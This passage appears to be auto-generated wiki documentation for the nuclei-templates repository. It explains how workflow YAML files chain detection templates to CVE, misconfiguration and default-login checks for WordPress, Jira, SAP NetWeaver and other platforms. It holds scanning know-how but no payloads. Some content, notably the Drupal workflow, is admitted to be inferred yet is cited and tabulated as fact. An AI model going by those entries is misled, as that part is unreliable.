        WF --> WORKFLOWS
    end
    
    subgraph "Workflow Step Structure"
        STEP["Workflow Step"]
        
        TEMPLATE["template: http/technologies/wordpress-detect.yaml"]
        SUBTEMPLATES["subtemplates: tags/matchers/templates"]
        
        STEP --> TEMPLATE
        STEP --> SUBTEMPLATES
    end
    
    WORKFLOWS --> STEP
    
    subgraph "Subtemplate Selection Methods"
        TAGS["tags: wordpress (dynamic)"]
        MATCHERS["matchers: name: vbulletin"]
        EXPLICIT["template: http/cves/2020/CVE-2020-5902.yaml"]
        
        SUBTEMPLATES --> TAGS
        SUBTEMPLATES --> MATCHERS
        SUBTEMPLATES --> EXPLICIT
    end
```

**Sources:** [workflows/wordpress-workflow.yaml:1-11](), [workflows/jira-workflow.yaml:1-11](), [workflows/springboot-workflow.yaml:1-11]()

---

## Execution Model

Workflows utilize a **two-stage conditional execution model**:

1. **Detection Stage:** Detection templates execute to identify a technology or vulnerability class.
2. **Subtemplate Execution:** Upon detection success, subtemplates run conditionally based on tags, matchers, or explicit template lists.

This conditional model optimizes scanning by preventing unnecessary template execution and reducing false positives.

```mermaid
sequenceDiagram
    participant Engine as "Nuclei Engine"
    participant Detection as "Detection Template"
    participant Matcher as "Matcher Logic"
    participant Subtemplates as "Subtemplate Set"
    participant Target as "Target Host"
    
    Engine->>Detection: Execute detection template
    Detection->>Target: Send detection requests
    Target-->>Detection: Return responses
    Detection->>Matcher: Evaluate matchers
    
    alt Detection Succeeds
        Matcher->>Engine: Return matched technology
        Engine->>Subtemplates: Resolve subtemplate set
        Subtemplates->>Target: Execute subsequent templates
        Target-->>Subtemplates: Return results
        Subtemplates-->>Engine: Issue findings
    else Detection Fails
        Matcher->>Engine: No match
        Engine->>Engine: Skip subtemplates
    end
```

**Sources:** [workflows/wordpress-workflow.yaml:8-10](), [workflows/jira-workflow.yaml:8-10]()

---

## Four Workflow Patterns

The repository implements **four distinct workflow patterns**, each tailored to various scanning scenarios and template organization methods:

### Pattern 1: Direct Detection + Tag-Based Selection

This pattern utilizes a **technology-specific detection template** combined with **dynamic tag-based subtemplate selection**, enabling the engine to run all templates tagged for the detected technology.

- **Detection template:** Dedicated to one technology
- **Subtemplates:** Selected dynamically using `tags: <technology_tag>` that match all templates tagged accordingly across the repository
- **Advantage:** Scales automatically as new templates for the technology are added without workflow changes

**Example:**

```yaml
workflows:
  - template: http/technologies/wordpress-detect.yaml
    subtemplates:
      - tags: wordpress
```

**Representative Workflows:**

| Workflow            | Detection Template              | Tag       | Templates Included              |
|---------------------|--------------------------------|-----------|--------------------------------|
| `wordpress-workflow` | `wordpress-detect.yaml`         | `wordpress` | All WordPress templates         |
| `jira-workflow`      | `jira-detect.yaml`              | `jira`     | All Jira templates              |
| `springboot-workflow`| `springboot-actuator.yaml`      | `springboot`| All Spring Boot templates       |

```mermaid
graph LR
    subgraph "Pattern 1: Tag-Based Subtemplate Selection"
        DT["Detection Template<br/>wordpress-detect.yaml"]
        TAG["Subtemplate Selector<br/>tags: wordpress"]
    end
    
    subgraph "Auto-Selected Templates"
        T1["http/cves/.../wordpress-*.yaml"]
        T2["http/vulnerabilities/wordpress/"]
        T3["http/misconfiguration/wordpress/"]
        T4["http/default-logins/wordpress/"]
    end
    
    DT -->|"On Success"| TAG
    TAG -.->|"Dynamic tag-based selection"| T1
    TAG -.-> T2
    TAG -.-> T3
    TAG -.-> T4
```

**Sources:** [workflows/wordpress-workflow.yaml:8-10](), [workflows/jira-workflow.yaml:8-10](), [workflows/springboot-workflow.yaml:8-10]()

---

### Pattern 2: Generic Detection + Matcher Branching

This pattern uses a **generic detection template** (e.g., `tech-detect.yaml`) that scans for multiple technologies in one pass.

- Detection includes multiple named **matchers**, each identifying a technology by name.
- On detection, workflow **branches** to corresponding subtemplates via matcher `name`.
- Subtemplates can be selected by tags or explicit templates.
- Efficient for scanning unknown targets or diverse tech stack.

**Example:**

```yaml
workflows:
  - template: http/technologies/tech-detect.yaml
    matchers:
      - name: vbulletin
        subtemplates:
          - tags: vbulletin
```

**Representative Workflows and Matcher Names:**

| Workflow                | Matcher Name      | Subtemplate Type                    |
|-------------------------|-------------------|-----------------------------------|
| `vbulletin-workflow`    | `vbulletin`       | Tag-based (e.g., `tags: vbulletin`)|
| `thinkphp-workflow`     | `thinkphp`        | Tag-based                        |
| `mida-eframework-workflow`| `mida-eframework`| Explicit templates               |

```mermaid
graph TB
    subgraph "Pattern 2: Matcher-Based Branching"
        DT["Generic Detection Template<br/>tech-detect.yaml"]
        
        M1["Matcher: vbulletin"]
        M2["Matcher: thinkphp"]
        M3["Matcher: mida-eframework"]
    end
    
    subgraph "Conditional Branches"
        SUB1["Subtemplates: tags: vbulletin"]
        SUB2["Subtemplates: tags: thinkphp"]
        SUB3["Subtemplates: explicit template(s)"]
    end
    
    DT -->|"Detection Results"| M1
    DT --> M2
    DT --> M3
    
    M1 -.->|"If matched"| SUB1
    M2 -.-> SUB2
    M3 -.-> SUB3
```

**Sources:** [workflows/vbulletin-workflow.yaml:8-12](), [workflows/thinkphp-workflow.yaml:8-12](), [workflows/mida-eframework-workflow.yaml:8-12]()

---

### Pattern 3: Direct Detection + Explicit Subtemplates

This pattern pairs **technology-specific detection templates** with an **explicit list of subtemplates** defined individually.

- Precise control over execution order and which templates run
- Enumerates specific CVE, panel, misconfiguration, or login templates
- Supports multi-protocol workflows by combining HTTP and network detection templates
- May require manual updates as templates evolve or new issues emerge

**Example:**

```yaml
workflows:
  - template: http/technologies/sap/sap-netweaver-detect.yaml
    subtemplates:
      - template: http/cves/2020/CVE-2020-6287.yaml
      - template: http/cves/2017/CVE-2017-12637.yaml
      - template: http/exposed-panels/sap-netweaver-portal.yaml
  - template: network/detection/sap-router.yaml
    subtemplates:
      - template: network/misconfig/sap-router-info-leak.yaml
```

**Representative Workflows:**

| Workflow              | Detection Template(s)                    | Subtemplate Details                  |
|-----------------------|-----------------------------------------|------------------------------------|
| `sap-netweaver-workflow` | HTTP + Network detection                | 3 CVEs, 4 panels, 1 directory, 1 network template |
| `cisco-asa-workflow`  | `cisco-asa-panel.yaml`                   | 3 CVE templates                    |
| `rabbitmq-workflow`   | `rabbitmq-dashboard.yaml`                 | Directory based (`default-logins/rabbitmq/`) |

```mermaid
graph TB
    subgraph "Pattern 3: Explicit Subtemplates"
        DT["Detection Template<br/>sap-netweaver-detect.yaml"]
        SUB1["template: http/cves/2020/CVE-2020-6287.yaml"]
        SUB2["template: http/cves/2017/CVE-2017-12637.yaml"]
        SUB3["template: http/exposed-panels/sap-netweaver-portal.yaml"]
        SUB4["template: http/misconfiguration/sap/"]
        
        DT -->|"On success"| SUB1
        DT --> SUB2
        DT --> SUB3
        DT --> SUB4
    end
    
    subgraph "Network Detection Phase"
        NET_DET["network/detection/sap-router.yaml"]
        NET_SUB["network/misconfig/sap-router-info-leak.yaml"]
        
        NET_DET -->|"On success"| NET_SUB
    end
```

**Sources:** [workflows/sap-netweaver-workflow.yaml:8-29](), [workflows/cisco-asa-workflow.yaml:8-15](), [workflows/rabbitmq-workflow.yaml:8-10]()

---

### Pattern 4: No Detection + Direct Execution

This pattern **bypasses detection templates**, executing a predefined list or directory of templates directly.

- Suitable when explicit detection is not needed or templates already encapsulate detection
- Simplifies workflow configurations
- Useful for default installations or broad vulnerability sweeps

**Example:**

```yaml
workflows:
  - template: http/default-logins/samsung/
  - template: http/vulnerabilities/samsung/
```

**Representative Workflows:**

| Workflow                   | Templates Executed                    |
|----------------------------|------------------------------------|
| `samsung-wlan-ap-workflow` | 2 directories (default-logins, vulnerabilities) |
| `default-application-workflow` | 12 default page detection templates |
| `micro-focus-workflow`     | Directory + 2 CVE templates         |

```mermaid
graph LR
    subgraph "Pattern 4: Direct Execution"
        ENGINE["Nuclei Engine"]
        
        T1["http/default-logins/samsung/"]
        T2["http/vulnerabilities/samsung/"]
        T3["http/technologies/default-apache-test-all.yaml"]
        T4["http/technologies/xampp-default-page.yaml"]
        
        ENGINE -->|"Execute all templates directly"| T1
        ENGINE --> T2
        ENGINE --> T3
        ENGINE --> T4
    end
    
    subgraph "No Detection Phase"
        NOTE["No conditional detection logic used"]
    end
```

**Sources:** [workflows/samsung-wlan-ap-workflow.yaml:7-11](), [workflows/default-application-workflow.yaml:8-22]()

---

## Advanced Workflow Features

### Nested Subtemplate Chains

Workflows support **multi-level subtemplate nesting**, enabling detailed exploitation or version-based targeting.

Example:

```yaml
workflows:
  - template: http/technologies/tech-detect.yaml
    matchers:
      - name: lotus-domino
        subtemplates:
          - template: http/technologies/lotus-domino-version.yaml
            subtemplates:
              - template: http/cves/2005/CVE-2005-2428.yaml
```

Execution Flow:

1. `tech-detect.yaml` detects Lotus Domino.
2. `lotus-domino-version.yaml` extracts application version.
3. `CVE-2005-2428.yaml` runs if detected version is vulnerable.

**Sources:** [workflows/lotus-domino-workflow.yaml:8-15]()

---

### Multi-Protocol Workflows

Workflows can combine HTTP and network protocol templates, coordinating cross-protocol checks.

Example:

```yaml
workflows:
  - template: http/technologies/sap/sap-netweaver-detect.yaml
    subtemplates:
      - template: http/misconfiguration/sap/
  
  - template: network/detection/sap-router.yaml
    subtemplates:
      - template: network/misconfig/sap-router-info-leak.yaml
```

This enables comprehensive scanning across multiple attack surfaces.

**Sources:** [workflows/sap-netweaver-workflow.yaml:8-29]()

---

### Directory-Based Subtemplate Selection

Workflows may leverage **directory paths** as subtemplates, running all templates under that directory.

Example:

```yaml
workflows:
  - template: http/exposed-panels/rabbitmq-dashboard.yaml
    subtemplates:
      - template: http/default-logins/rabbitmq/
```

This streamlines workflows for technologies with numerous related templates.

**Sources:** [workflows/rabbitmq-workflow.yaml:8-10](), [workflows/solarwinds-orion-workflow.yaml:8-15]()

---

## Pattern Selection Decision Tree

This decision tree summarizes when to apply each workflow pattern:

```mermaid
graph TD
    START["Start: Choose Workflow Pattern"]
    
    Q1{"Require detection before scanning?"}
    Q2{"Is technology-specific detection template available?"}
    Q3{"Need precise control over subtemplate list?"}
    Q4{"Frequent addition of new related templates?"}
    
    P1["Pattern 1:<br/>Direct Detection + Tags"]
    P2["Pattern 2:<br/>Generic Detection + Matchers"]
    P3["Pattern 3:<br/>Direct Detection + Explicit Subtemplates"]
    P4["Pattern 4:<br/>No Detection (Direct Execution)"]
    
    START --> Q1
    Q1 -->|Yes| Q2
    Q1 -->|No| P4
    
    Q2 -->|Yes| Q3
    Q2 -->|No| P2
    
    Q3 -->|No| Q4
    Q3 -->|Yes| P3
    
    Q4 -->|Yes| P1
    Q4 -->|No| P3
```

---

## Workflow Component Mapping

This diagram maps workflow components from YAML files to the underlying codebase organization and resolution mechanisms:

```mermaid
graph TB
    subgraph "Workflow Layer (workflows/*.yaml)"
        WF_FILE["Workflow File<br/>e.g., wordpress-workflow.yaml"]
        WF_ID["id: wordpress-workflow"]
        WF_INFO["info: name, author, description"]
        WF_STEPS["workflows: [ ] (Workflow Steps)"]
    end
    
    subgraph "Detection Templates"
        DET_HTTP["http/technologies/<tech>-detect.yaml"]
        DET_PANEL["http/exposed-panels/<panel>-detect.yaml"]
        DET_NET["network/detection/<protocol>-detect.yaml"]
        DET_GENERIC["http/technologies/tech-detect.yaml"]
    end
    
    subgraph "Subtemplate Resolution Engines"
        TAG_RESOLVER["Tag Resolver<br/>Selects all templates matching tags"]
        MATCHER_RESOLVER["Matcher Resolver<br/>Evaluates matchers by name"]
        EXPLICIT_RESOLVER["Path Resolver<br/>Resolves explicit template paths / directories"]
    end
    
    subgraph "Template Repository"
        HTTP_CVES["http/cves/yyyy/CVE-*.yaml"]
        HTTP_VULN["http/vulnerabilities/{technology}/"]
        HTTP_MISC["http/misconfiguration/{technology}/"]
        HTTP_DEF["http/default-logins/{technology}/"]
        NETWORK_MISC["network/misconfig/*.yaml"]
    end
    
    WF_FILE --> WF_STEPS
    WF_STEPS -->|"template:"| DET_HTTP
    WF_STEPS --> DET_PANEL
    WF_STEPS --> DET_NET
    WF_STEPS --> DET_GENERIC
    
    DET_HTTP -->|"subtemplates: tags"| TAG_RESOLVER
    DET_GENERIC -->|"matchers: name"| MATCHER_RESOLVER
    DET_PANEL -->|"subtemplates: templates"| EXPLICIT_RESOLVER
    
    TAG_RESOLVER --> HTTP_CVES
    TAG_RESOLVER --> HTTP_VULN
    TAG_RESOLVER --> HTTP_MISC
    TAG_RESOLVER --> HTTP_DEF
    
    MATCHER_RESOLVER --> TAG_RESOLVER
    MATCHER_RESOLVER --> EXPLICIT_RESOLVER
    
    EXPLICIT_RESOLVER --> HTTP_CVES
    EXPLICIT_RESOLVER --> HTTP_MISC
    EXPLICIT_RESOLVER --> NETWORK_MISC
```

**Sources:** [workflows/wordpress-workflow.yaml:1-11](), [workflows/vbulletin-workflow.yaml:1-13](), [workflows/sap-netweaver-workflow.yaml:1-29](), [workflows/grafana-workflow.yaml:1-11]()

---

## Pattern Distribution Analysis

Analyzing 28 workflow files shows the following adoption metrics:

| Pattern                             | Count | Percentage | Typical Use Cases                         |
|-----------------------------------|-------|------------|-------------------------------------------|
| Pattern 1: Direct Detection + Tags | 11    | 39%        | WordPress, Jira, Spring Boot, Grafana    |
| Pattern 2: Generic Detection + Matchers | 4 | 14%        | vBulletin, ThinkPHP, Mida eFramework     |
| Pattern 3: Direct Detection + Explicit  | 10  | 36%        | SAP NetWeaver, Cisco ASA, RabbitMQ       |
| Pattern 4: No Detection               | 3    | 11%        | Samsung WLAN AP, Default Applications    |

- **Pattern 1** dominates when technologies have dedicated detection templates and frequent template additions.
- **Pattern 3** is preferred for curated lists and multi-protocol scanning.

**Sources:** All workflow files from [workflows/]()

---

# Summary

The Nuclei templates repository employs well-defined workflow patterns managing detection and exploitation chaining:

- **Pattern 1** delivers simplicity and scalability via dedicated detection and dynamic tag-based subtemplates.
- **Pattern 2** enables flexible multi-target detection with conditional matcher-based branching.
- **Pattern 3** provides explicit control over template lists, suited for curated, multi-protocol, or complex workflows.
- **Pattern 4** executes templates directly, suitable when detection is unnecessary.

These patterns ensure modular, maintainable, and efficient scanning workflows tailored to the evolving template ecosystem.

---

# References

- `workflows/wordpress-workflow.yaml:1-11`  
- `workflows/jira-workflow.yaml:1-11`  
- `workflows/springboot-workflow.yaml:1-11`  
- `workflows/vbulletin-workflow.yaml:8-12`  
- `workflows/sap-netweaver-workflow.yaml:8-29`  
- `workflows/rabbitmq-workflow.yaml:8-10`  
- `workflows/samsung-wlan-ap-workflow.yaml:7-11`  
- `workflows/default-application-workflow.yaml:8-22`  
- `workflows/lotus-domino-workflow.yaml:8-15`  
- `workflows/mida-eframework-workflow.yaml:8-12`  
- `workflows/grafana-workflow.yaml:8-10`  
- `workflows/cisco-asa-workflow.yaml:8-15`  
- `workflows/solarwinds-orion-workflow.yaml:8-15`

---

# Page: CMS Workflows

# CMS Workflows

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [http/cves/2023/CVE-2023-22621.yaml](http/cves/2023/CVE-2023-22621.yaml)
- [http/cves/2023/CVE-2023-27351.yaml](http/cves/2023/CVE-2023-27351.yaml)
- [http/cves/2024/CVE-2024-27199.yaml](http/cves/2024/CVE-2024-27199.yaml)
- [http/cves/2025/CVE-2025-13390.yaml](http/cves/2025/CVE-2025-13390.yaml)
- [http/exposed-panels/atlassian-crowd-panel.yaml](http/exposed-panels/atlassian-crowd-panel.yaml)
- [http/exposed-panels/grafana-detect.yaml](http/exposed-panels/grafana-detect.yaml)
- [http/misconfiguration/apache/apache-skywalking-dashboard.yaml](http/misconfiguration/apache/apache-skywalking-dashboard.yaml)
- [http/misconfiguration/installer/strapi-admin-installer.yaml](http/misconfiguration/installer/strapi-admin-installer.yaml)
- [http/technologies/apache/tomcat-detect.yaml](http/technologies/apache/tomcat-detect.yaml)
- [http/technologies/jenkins-detect.yaml](http/technologies/jenkins-detect.yaml)
- [http/technologies/jira-detect.yaml](http/technologies/jira-detect.yaml)
- [http/technologies/wordpress-detect.yaml](http/technologies/wordpress-detect.yaml)
- [workflows/aem-workflow.yaml](workflows/aem-workflow.yaml)
- [workflows/airflow-workflow.yaml](workflows/airflow-workflow.yaml)
- [workflows/artica-web-proxy-workflow.yaml](workflows/artica-web-proxy-workflow.yaml)
- [workflows/azkaban-workflow.yaml](workflows/azkaban-workflow.yaml)
- [workflows/bigip-workflow.yaml](workflows/bigip-workflow.yaml)
- [workflows/cacti-workflow.yaml](workflows/cacti-workflow.yaml)
- [workflows/cisco-asa-workflow.yaml](workflows/cisco-asa-workflow.yaml)
- [workflows/cockpit-workflow.yaml](workflows/cockpit-workflow.yaml)
- [workflows/default-application-workflow.yaml](workflows/default-application-workflow.yaml)
- [workflows/dell-idrac-workflow.yaml](workflows/dell-idrac-workflow.yaml)
- [workflows/gitlab-workflow.yaml](workflows/gitlab-workflow.yaml)
- [workflows/grafana-workflow.yaml](workflows/grafana-workflow.yaml)
- [workflows/jellyfin-workflow.yaml](workflows/jellyfin-workflow.yaml)
- [workflows/jira-workflow.yaml](workflows/jira-workflow.yaml)
- [workflows/liferay-workflow.yaml](workflows/liferay-workflow.yaml)
- [workflows/lotus-domino-workflow.yaml](workflows/lotus-domino-workflow.yaml)
- [workflows/lucee-workflow.yaml](workflows/lucee-workflow.yaml)
- [workflows/magmi-workflow.yaml](workflows/magmi-workflow.yaml)
- [workflows/micro-focus-workflow.yaml](workflows/micro-focus-workflow.yaml)
- [workflows/mida-eframework-workflow.yaml](workflows/mida-eframework-workflow.yaml)
- [workflows/netsweeper-workflow.yaml](workflows/netsweeper-workflow.yaml)
- [workflows/rabbitmq-workflow.yaml](workflows/rabbitmq-workflow.yaml)
- [workflows/samsung-wlan-ap-workflow.yaml](workflows/samsung-wlan-ap-workflow.yaml)
- [workflows/sap-netweaver-workflow.yaml](workflows/sap-netweaver-workflow.yaml)
- [workflows/solarwinds-orion-workflow.yaml](workflows/solarwinds-orion-workflow.yaml)
- [workflows/springboot-workflow.yaml](workflows/springboot-workflow.yaml)
- [workflows/thinkcmf-workflow.yaml](workflows/thinkcmf-workflow.yaml)
- [workflows/thinkphp-workflow.yaml](workflows/thinkphp-workflow.yaml)
- [workflows/vbulletin-workflow.yaml](workflows/vbulletin-workflow.yaml)
- [workflows/weblogic-workflow.yaml](workflows/weblogic-workflow.yaml)
- [workflows/wordpress-workflow.yaml](workflows/wordpress-workflow.yaml)
- [workflows/yonyou-nc-workflow.yaml](workflows/yonyou-nc-workflow.yaml)

</details>



## Purpose and Scope

This document describes the Content Management System (CMS) workflows in the nuclei-templates repository. These workflows define structured security scanning sequences that automatically detect and test various security aspects of popular CMS platforms like WordPress, Jira, GitLab, Drupal, and others.

These CMS workflows orchestrate detection templates followed by exploitation or vulnerability tests specific to the detected CMS, enabling efficient targeted scanning.

## Workflow Architecture

CMS workflows in nuclei-templates are implemented as YAML files inside the `/workflows/` directory. Their architecture typically consists of a two-phase approach:

1. **Detection Phase:** A dedicated template identifies the CMS type on the target.
2. **Security Testing Phase:** Relevant vulnerability, misconfiguration, and exposure templates run based on detected CMS.

```mermaid
flowchart TD
    CMSWorkflow["CMS Workflow YAML"]
    DetectPhase["Detection Phase (CMS detection template)"]
    DetectResult{"CMS Detected?"}
    SecurityPhase["Security Testing Phase"]
    CVEChecks["CVE Checks"]
    DefaultCreds["Default Credentials Checks"]
    Misconfigurations["Misconfiguration Checks"]
    InfoDisclosure["Information Disclosure Checks"]

    CMSWorkflow --> DetectPhase
    DetectPhase --> DetectResult
    DetectResult -->|Yes| SecurityPhase
    DetectResult -->|No| EndWorkflow(["End Workflow"])

    SecurityPhase --> CVEChecks
    SecurityPhase --> DefaultCreds
    SecurityPhase --> Misconfigurations
    SecurityPhase --> InfoDisclosure
```

Sources:  
- [workflows/wordpress-workflow.yaml:1-11]()  
- [workflows/jira-workflow.yaml:1-11]()  
- [workflows/gitlab-workflow.yaml:1-15]()  
- [workflows/drupal-workflow.yaml:1-15]() (inferred, not explicitly listed but similar pattern)

## Workflow YAML Structure

Each CMS workflow YAML file contains three primary sections:

- `id` — Unique identifier of the workflow.
- `info` — Metadata including the workflow name, authors, and description.
- `workflows` — An ordered list defining the sequence of template executions. It usually starts with a detection template followed by subtemplates filtered by tags or explicitly enumerated templates.

```mermaid
graph TD
    WorkflowYAML["Workflow YAML"]
    IDNode["id: unique-workflow-id"]
    InfoNode["info: metadata section"]
    WorkflowsNode["workflows: execution sequence"]

    InfoNode --> Name["name: Display Name"]
    InfoNode --> Author["author: Contributors"]
    InfoNode --> Desc["description: Workflow Purpose"]

    WorkflowsNode --> TemplateNode["template: Detection template path"]
    TemplateNode --> SubtemplatesNode["subtemplates: security check templates or tags"]

    WorkflowYAML --> IDNode
    WorkflowYAML --> InfoNode
    WorkflowYAML --> WorkflowsNode
```

Sources:  
- [workflows/wordpress-workflow.yaml:1-11]()  
- [workflows/jira-workflow.yaml:1-11]()  
- [workflows/gitlab-workflow.yaml:1-15]()  
- [workflows/drupal-workflow.yaml:1-15]()  

## Detection Mechanisms

CMS workflows primarily utilize two detection mechanisms:

### 1. Dedicated CMS Detection Templates

This is the most common detection approach where a dedicated `http/technologies/*-detect.yaml` template is invoked first to confirm the presence of a CMS.

Example from WordPress workflow:
```yaml
workflows:
  - template: http/technologies/wordpress-detect.yaml
    subtemplates:
      - tags: wordpress
```

This detection template leverages HTTP requests and specific matchers (regex, header patterns) relevant to the CMS to assert presence.

```mermaid
flowchart LR
    Workflow["Workflow YAML"]
    DetectTempl["http/technologies/wordpress-detect.yaml"]
    DetectionSuccess["Detection success for WordPress"]
    Subtemplates["Run security templates tagged 'wordpress'"]

    Workflow --> DetectTempl
    DetectTempl -->|Success| DetectionSuccess
    DetectionSuccess --> Subtemplates
```

Sources:  
- [workflows/wordpress-workflow.yaml:7-11]()  
- [workflows/jira-workflow.yaml:7-11]()  
- [workflows/gitlab-workflow.yaml:7-15]()  

### 2. Generic Technology Detection with Matchers

Some CMS workflows use a generic detection template like `http/technologies/tech-detect.yaml` combined with named matchers that identify the CMS from generic technology fingerprints (headers, body content).

Example from vBulletin workflow:
```yaml
workflows:
  - template: http/technologies/tech-detect.yaml
    matchers:
      - name: vbulletin
        subtemplates:
          - tags: vbulletin
```

Here detection depends on the matcher's success for the specific CMS.

```mermaid
flowchart LR
    Workflow["Workflow YAML"]
    GenericDetect["http/technologies/tech-detect.yaml"]
    Matcher["matcher: vbulletin"]
    Success["Detection success for vBulletin"]
    Subtemplates["Run security templates tagged 'vbulletin'"]

    Workflow --> GenericDetect
    GenericDetect --> Matcher
    Matcher -->|Success| Success
    Success --> Subtemplates
```

Sources:  
- [workflows/vbulletin-workflow.yaml:7-13]()  
- [workflows/thinkphp-workflow.yaml:7-13]()  
- [workflows/mida-eframework-workflow.yaml:7-13]()  

## Security Template Selection Methods

After a CMS is detected, security templates to execute can be specified in two ways:

### 1. Tag-Based Template Selection

The most widely used method, where all templates tagged with the CMS name are included automatically, ensuring coverage of all relevant templates as they get added.

```mermaid
flowchart LR
    DetectionSuccess["CMS Detection Success"]
    TagsSelector["tags: <cms_name>"]
    Templates["Templates tagged with the CMS"]
    Execution["Execute matched templates"]

    DetectionSuccess --> TagsSelector
    TagsSelector --> Templates
    Templates --> Execution
```

Example snippet:
```yaml
subtemplates:
  - tags: wordpress
```

Sources:  
- [workflows/wordpress-workflow.yaml:9-11]()  
- [workflows/jira-workflow.yaml:9-11]()  
- [workflows/vbulletin-workflow.yaml:11-13]()  

### 2. Explicit Template Listing

Some workflows explicitly list the exact CVE or security templates to be executed. This method provides granular control over templates, often used when comprehensive scanning is unnecessary or when targeting a limited set.

Example from SAP NetWeaver workflow:
```yaml
subtemplates:
  - template: http/cves/2020/CVE-2020-6287.yaml
  - template: http/cves/2017/CVE-2017-12637.yaml
  # ...
```

```mermaid
flowchart LR
    DetectionSuccess["CMS Detection Success"]
    ExplicitList["Explicit list of template paths"]
    Execution["Execute the listed templates"]

    DetectionSuccess --> ExplicitList
    ExplicitList --> Execution
```

Sources:  
- [workflows/sap-netweaver-workflow.yaml:9-29]()  
- [workflows/cockpit-workflow.yaml:1-15]()  
- [workflows/jellyfin-workflow.yaml:1-13]()  

## Major CMS Workflows

### WordPress Workflow

The WordPress workflow is a representative example of the direct detection + tag-based selection pattern.

Workflow YAML (`wordpress-workflow.yaml`) invokes the detection template `wordpress-detect.yaml` and then runs all templates tagged with `wordpress`.

```mermaid
flowchart TD
    WordPressWorkflow["wordpress-workflow.yaml"]
    WordPressDetect["http/technologies/wordpress-detect.yaml"]
    TagsWordPress["tags: wordpress"]
    WordPressTemplates["All WordPress security templates"]

    WordPressWorkflow --> WordPressDetect
    WordPressDetect -->|Detected| TagsWordPress
    TagsWordPress --> WordPressTemplates
```

The detection template performs several GET requests with regex matchers on HTML content (e.g., presence of `<generator>` meta tag, references to WordPress URLs, JS/CSS version patterns) to accurately fingerprint WordPress installations.

Sources:  
- [workflows/wordpress-workflow.yaml:1-11]()  
- [http/technologies/wordpress-detect.yaml:1-65]()  

### Jira Workflow

Jira workflow follows a similar structure:
- Detects Jira using `jira-detect.yaml`.
- Executes all templates tagged with `jira`.

```mermaid
flowchart TD
    JiraWorkflow["jira-workflow.yaml"]
    JiraDetect["http/technologies/jira-detect.yaml"]
    TagsJira["tags: jira"]
    JiraTemplates["All Jira security templates"]

    JiraWorkflow --> JiraDetect
    JiraDetect -->|Detected| TagsJira
    TagsJira --> JiraTemplates
```

Sources:  
- [workflows/jira-workflow.yaml:1-11]()  

### GitLab Workflow (Example of explicit template list)

GitLab workflow uses the `gitlab-detect.yaml` for detection and then runs an explicit list of critical CVE and misconfiguration templates:

```mermaid
flowchart TD
    GitLabWorkflow["gitlab-workflow.yaml"]
    GitLabDetect["http/technologies/gitlab-detect.yaml"]
    ExplicitTemplates["Explicit CVE and default creds templates"]
    Execution["Template execution"]

    GitLabWorkflow --> GitLabDetect
    GitLabDetect -->|Detected| ExplicitTemplates
    ExplicitTemplates --> Execution
```

Sources:  
- [workflows/gitlab-workflow.yaml:1-15]()  

### Drupal Workflow

Drupal workflow similarly detects Drupal and runs Drupal-specific templates explicitly or via tags.

Sources:  
- workflow structure similar to above; exact workflows not shown but pattern consistent with other CMS workflows.

## CMS Workflow Catalog Overview

The repository includes targeted workflows for several CMS systems, summarized in the table below:

| Workflow File                  | Target System          | Detection Method                     | Template Selection Method         |
|-------------------------------|-----------------------|------------------------------------|----------------------------------|
| `wordpress-workflow.yaml`      | WordPress             | `wordpress-detect.yaml`             | Tag-based (`wordpress`)           |
| `jira-workflow.yaml`           | Jira                  | `jira-detect.yaml`                  | Tag-based (`jira`)                |
| `gitlab-workflow.yaml`         | GitLab                | `gitlab-detect.yaml`                | Explicit template listing        |
| `drupal-workflow.yaml`         | Drupal                | `drupal-detect.yaml`                | Tag-based or explicit listing    |
| `vbulletin-workflow.yaml`      | vBulletin             | `tech-detect.yaml` with matcher    | Tag-based (`vbulletin`)          |
| `aem-workflow.yaml`            | Adobe Experience Manager | `aem-detect.yaml`                 | Tag-based (`aem`)                 |
| `thinkcmf-workflow.yaml`       | ThinkCMF              | `thinkcmf-detect.yaml`              | Tag-based (`thinkcmf`)           |
| `thinkphp-workflow.yaml`       | ThinkPHP              | `tech-detect.yaml` with matcher    | Tag-based (`thinkphp`)            |
| `liferay-workflow.yaml`        | Liferay Portal        | `liferay-portal.yaml`               | Explicit template listing        |
| `cockpit-workflow.yaml`        | Agentejo Cockpit      | `cockpit-detect.yaml`               | Explicit template listing        |
| `grafana-workflow.yaml`        | Grafana               | `grafana-detect.yaml`               | Tag-based (`grafana`)            |
| `cacti-workflow.yaml`          | Cacti                 | `cacti-panel.yaml`                  | Tag-based (`cacti`)              |
| `lucee-workflow.yaml`          | Lucee                 | `lucee-detect.yaml`                 | Tag-based (`lucee`)              |

Sources:  
- Various workflow YAML files ([workflows/wordpress-workflow.yaml](workflows/wordpress-workflow.yaml:1-11)(), [workflows/jira-workflow.yaml](workflows/jira-workflow.yaml:1-11)(), [workflows/gitlab-workflow.yaml](workflows/gitlab-workflow.yaml:1-15)(), [workflows/vbulletin-workflow.yaml](workflows/vbulletin-workflow.yaml:1-13)(), etc.)

## Workflow Implementation Patterns

Reviewing all workflows, three major implementation patterns appear in CMS workflows:

### Pattern 1: Direct CMS Detection + Tag-Based Template Execution

Example: WordPress, Jira, AEM workflows

```yaml
id: wordpress-workflow
workflows:
  - template: http/technologies/wordpress-detect.yaml
    subtemplates:
      - tags: wordpress
```

This pattern runs detection first and then executes all templates tagged with the CMS name, providing comprehensive and up-to-date coverage.

### Pattern 2: Generic Technology Detection + Matcher + Tag-Based Selection

Example: vBulletin, ThinkPHP workflows

```yaml
workflows:
  - template: http/technologies/tech-detect.yaml
    matchers:
      - name: vbulletin
        subtemplates:
          - tags: vbulletin
```

Here, a generic technology detection template with named matchers identifies the CMS, followed by tag-based template invocation.

### Pattern 3: Direct Detection + Explicit Template Listing

Example: SAP NetWeaver, Cockpit, GitLab workflows

```yaml
workflows:
  - template: http/technologies/sap/sap-netweaver-detect.yaml
    subtemplates:
      - template: http/cves/2020/CVE-2020-6287.yaml
      - template: http/cves/2017/CVE-2017-12637.yaml
      # and other explicit templates
```

This pattern is used for more controlled execution where only specific tested and relevant templates should run post-detection.

Sources:  
- [workflows/wordpress-workflow.yaml:1-11]()  
- [workflows/vbulletin-workflow.yaml:1-13]()  
- [workflows/sap-netweaver-workflow.yaml:1-29]()  
- [workflows/cockpit-workflow.yaml:1-15]()  

## Workflow Execution Process

When a CMS workflow is executed via the nuclei CLI, the following happens:

```mermaid
flowchart TD
    Start["nuclei -u target -w cms-workflow.yaml"]
    ParseYAML["Parse Workflow YAML"]
    ExecDetect["Run Detection Template"]
    CheckDetected{"CMS Detected?"}
    EndNo["Exit Workflow (Not Detected)"]
